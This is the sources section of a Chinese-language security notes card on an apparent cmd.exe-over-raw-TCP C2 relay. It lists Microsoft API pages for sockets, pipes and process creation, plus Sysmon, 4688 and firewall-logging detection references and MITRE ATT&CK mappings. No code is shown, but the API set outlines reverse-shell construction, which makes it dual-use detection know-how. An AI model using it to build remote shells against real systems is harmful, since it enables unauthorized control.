- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[按 XML 字段名读取 Windows 4688 进程事件](../../../../Windows/基础与实践/按 XML 字段名读取 Windows 4688 进程事件.md)、[为 4688 PowerShell 筛选规则写清 Sigma 字段前提](../../../../检测响应/Sigma规则/为 4688 PowerShell 筛选规则写清 Sigma 字段前提.md)、[Sysinternals：Sysmon 与 AccessChk 官方手册](../../../../参考资料/来源说明/Sysinternals：Sysmon 与 AccessChk 官方手册.md)：检测观测与字段判读衔接资料，仅作相对链接，未复制其正文。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：WSAStartup | <https://learn.microsoft.com/en-us/windows/win32/api/winsock/nf-winsock-wsastartup> | 签名、`wVersionRequired`、返回码（`WSASYSNOTREADY`、`WSAVERNOTSUPPORTED` 等，直接返回不需 `WSAGetLastError`）、每个成功调用对应一次 `WSACleanup`、确认 `wVersion` 2.2 的示例、链接 `Ws2_32.lib` |
| Microsoft Learn：socket | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-socket> | 签名、`AF_INET`/`SOCK_STREAM`/`IPPROTO_TCP` 参数、`INVALID_SOCKET` 与 `WSAGetLastError`、须先成功调用 `WSAStartup` |
| Microsoft Learn：connect | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-connect> | 签名、非阻塞 `connect` 返回 `WSAEWOULDBLOCK`、用 `select` 时成功在 `writefds` 失败在 `exceptfds`、错误码 `WSAECONNREFUSED`/`WSAETIMEDOUT`/`WSAENETUNREACH` 等 |
| Microsoft Learn：bind | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-bind> | 签名、`listen` 前必须 `bind`、`WSAEADDRINUSE`（同一地址端口已被绑定且未设 `SO_REUSEADDR`）、`WSAEACCES`、`WSAEADDRNOTAVAIL`、`SO_EXCLUSIVEADDRUSE` 说明 |
| Microsoft Learn：listen | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-listen> | 签名、`backlog` 与 `SOMAXCONN` 含义、须先 `bind`、队列满时对端收到 `WSAECONNREFUSED` |
| Microsoft Learn：accept | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-accept> | 签名、`addr`/`addrlen` 输入输出、`INVALID_SOCKET` 与错误码（`WSAEWOULDBLOCK`、`WSAECONNRESET`、`WSAEINVAL` 等）、须先 `listen` |
| Microsoft Learn：select | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-select> | 签名、`nfds` 被忽略、非阻塞 `connect` 成功在 `writefds` 失败在 `exceptfds` 且需 `getsockopt(SO_ERROR)`、返回 0 为超时、`timeval {0,0}` 立即轮询、`WSAEINVAL` 条件 |
| Microsoft Learn：ioctlsocket | <https://learn.microsoft.com/en-us/windows/win32/api/winsock/nf-winsock-ioctlsocket> | 签名、`FIONBIO` 模式开关（`argp` 非 0 非阻塞、0 阻塞）、`SOCKET_ERROR` 与 `WSAGetLastError` |
| Microsoft Learn：getsockopt | <https://learn.microsoft.com/en-us/windows/win32/api/winsock/nf-winsock-getsockopt> | 签名、`optval`/`optlen` 语义、`SO_ERROR` 返回并清除套接字错误码（0 为成功，用于非阻塞 `connect` 判定） |
| Microsoft Learn：shutdown | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-shutdown> | 签名、`how` 取 `SD_RECEIVE`/`SD_SEND`/`SD_BOTH`；`SD_SEND` 后仍可继续读取；失败返回 `SOCKET_ERROR` 并用 `WSAGetLastError` 取 `WSAENOTCONN`、`WSAENETRESET`、`WSAEINPROGRESS` 等；进程退出时套接字关闭，`SO_LINGER` 决定是否等待未发数据 |
| Microsoft Learn：recv | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-recv> | 签名、缓冲区与 `flags`；返回 `0` 表示对端已优雅关闭发送方向（应停止再接收）；`SOCKET_ERROR` 时 `WSAGetLastError` 为 `WSAECONNRESET`、`WSAECONNABORTED`、`WSAETIMEDOUT` 等，阻塞套接字等待数据时不返回 `WSAEWOULDBLOCK` |
| Microsoft Learn：CreatePipe | <https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe> | 签名、`SECURITY_ATTRIBUTES.bInheritHandle=TRUE` 使两端句柄可继承、`nSize=0` 取系统默认缓冲区大小、经 `hReadPipe`/`hWritePipe` 返回句柄、失败返回 0 与 `GetLastError`（如 `ERROR_ACCESS_DENIED`）；所有写端关闭后读端 `ReadFile` 得到 `ERROR_BROKEN_PIPE` |
| Microsoft Learn：SetHandleInformation | <https://learn.microsoft.com/en-us/windows/win32/api/handleapi/nf-handleapi-sethandleinformation> | 签名、`dwMask=HANDLE_FLAG_INHERIT`、`dwFlags=0` 清除继承标志（父进程保留的管道端不传入子进程）、失败返回 0 与 `GetLastError` |
| Microsoft Learn：CreateProcessW | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> | 签名、`lpCommandLine` 指向可写缓冲区（函数可能原地改写）、`bInheritHandles=TRUE` 且 `EXTENDED_STARTUPINFO_PRESENT` 时由 `PROC_THREAD_ATTRIBUTE_HANDLE_LIST` 限定只继承列出的句柄、`CREATE_NO_WINDOW` 为控制台程序不创建窗口、`STARTF_USESTDHANDLES` 使 `hStdInput`/`hStdOutput`/`hStdError` 生效且须为可继承句柄、`PROCESS_INFORMATION` 的 `hProcess`/`hThread` 需 `CloseHandle`、失败错误如 `ERROR_FILE_NOT_FOUND` 与 `ERROR_ACCESS_DENIED` |
| Microsoft Learn：InitializeProcThreadAttributeList | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-initializeprocthreadattributelist> | 两步调用：先以 `lpAttributeList=NULL` 取所需大小（返回 `FALSE` 且 `GetLastError` 为 `ERROR_INSUFFICIENT_BUFFER`），分配内存后再初始化；须先调用本函数才能调用 `UpdateProcThreadAttribute`；用完调用 `DeleteProcThreadAttributeList` |
| Microsoft Learn：UpdateProcThreadAttribute | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute> | 签名、`PROC_THREAD_ATTRIBUTE_HANDLE_LIST` 传入句柄数组（`lpValue`）与字节长度（`cbSize`）、`dwFlags` 含 `PROC_THREAD_ATTRIBUTE_INPUT`、每个属性只能设置一次；与 `EXTENDED_STARTUPINFO_PRESENT` 搭配才生效 |
| Microsoft Learn：Process Creation Flags | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-creation-flags> | `CREATE_NO_WINDOW`（控制台应用以无控制台窗口运行，标准句柄仍可由 `STARTUPINFO` 重定向）、`EXTENDED_STARTUPINFO_PRESENT`（使 `STARTUPINFOEX` 生效，可与 `CREATE_NO_WINDOW` 组合）、`CREATE_NEW_CONSOLE` 与 `DETACHED_PROCESS` 的对照 |
| Microsoft Learn：ReadFile | <https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-readfile> | 签名；同步读管道时若字节数等于请求值则阻塞等待更多数据，返回 `TRUE` 且读到 0 字节表示写端已全部关闭；失败且 `GetLastError` 为 `ERROR_BROKEN_PIPE` 即管道写端关闭（EOF）、`ERROR_OPERATION_ABORTED` 为被 `CancelSynchronousIo` 取消；`lpOverlapped=NULL` 时为同步读 |
| Microsoft Learn：WriteFile | <https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-writefile> | 签名；向管道写入，失败时 `GetLastError` 为 `ERROR_BROKEN_PIPE` 或 `ERROR_NO_DATA` 表示读端已关闭；`lpOverlapped=NULL` 时为同步写，写满管道缓冲区前会阻塞 |
| Microsoft Learn：CancelSynchronousIo | <https://learn.microsoft.com/en-us/windows/win32/FileIO/cancelsynchronousio-func> | 签名、参数 `hThread` 需 `THREAD_TERMINATE` 访问权、取消该线程正在进行的同步 I/O 并使其以 `ERROR_OPERATION_ABORTED` 返回；无可取消操作时返回 0 且 `GetLastError` 为 `ERROR_NOT_FOUND`；要求 Windows Vista 及以上 |
| Microsoft Learn：Sysmon 事件 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 事件 1 ProcessCreate（`ProcessId`、`Image`、`CommandLine`、`ParentImage`、`ParentCommandLine` 等）、事件 3 NetworkConnect（记录进程发起的 TCP/UDP 连接，默认不启用，需在配置中显式加入）、事件 11 FileCreate、事件 22 DnsQuery（`QueryName`、`QueryResults`）的定义与用途 |
| Microsoft Sysinternals：Sysmon | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 下载页与各事件的筛选字段：事件 1 为 `Image`、`CommandLine`、`ParentImage`，事件 3 为 `Image`、`DestinationIp`、`DestinationPort`；事件 3 默认禁用的说明 |
| Microsoft Learn：安全审核事件 4688 | <https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4688> | 需启用“审核进程创建”策略；默认不含命令行，启用“在进程创建事件中包括命令行”后才有“进程命令行”字段；字段含 `NewProcessName`、`CreatorProcessName`（版本 2）、`NewProcessId`、`ProcessId`、`TokenElevationType`、`MandatoryLabel` |
| Microsoft Learn：Configure Windows Firewall logging | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/network-security/windows-firewall/configure-logging> | Windows 防火墙默认不记录允许连接；可用 `netsh advfirewall set allprofiles logging allowedconnections enable` 与 `droppedconnections enable` 开启、`disable` 关闭；默认日志 `%windir%\system32\logfiles\firewall\pfirewall.log`；日志目录与文件需为 `NT SERVICE\mpssvc` 授予权限；日志以 `#Fields:` 头行声明列顺序 |
| MITRE ATT&CK：T1059.003 | <https://attack.mitre.org/techniques/T1059/003/> | Windows Command Shell：交互式滥用 `cmd.exe` 并经 C2 通道转发输入与输出，与本卡 client/listen 中继一致 |
| MITRE ATT&CK：T1095 | <https://attack.mitre.org/techniques/T1095/> | Non-Application Layer Protocol：使用 TCP 等非应用层协议承载命令与控制，对应本卡裸 TCP 流 |
| MITRE ATT&CK：T1571 | <https://attack.mitre.org/techniques/T1571/> | Non-Standard Port：通信使用非标准服务端口，对应 `4444` 或 `--c2-port` 指定端口 |
| MITRE ATT&CK：T1041 | <https://attack.mitre.org/techniques/T1041/> | Exfiltration Over C2 Channel：经既有 C2 通道外传数据 |
| MITRE ATT&CK：T1071 | <https://attack.mitre.org/techniques/T1071/> | Application Layer Protocol：子技术为 Web、文件传输、邮件、DNS、发布订阅等应用层协议；本卡无应用层协议封装，仅作对照，不据此回填 |
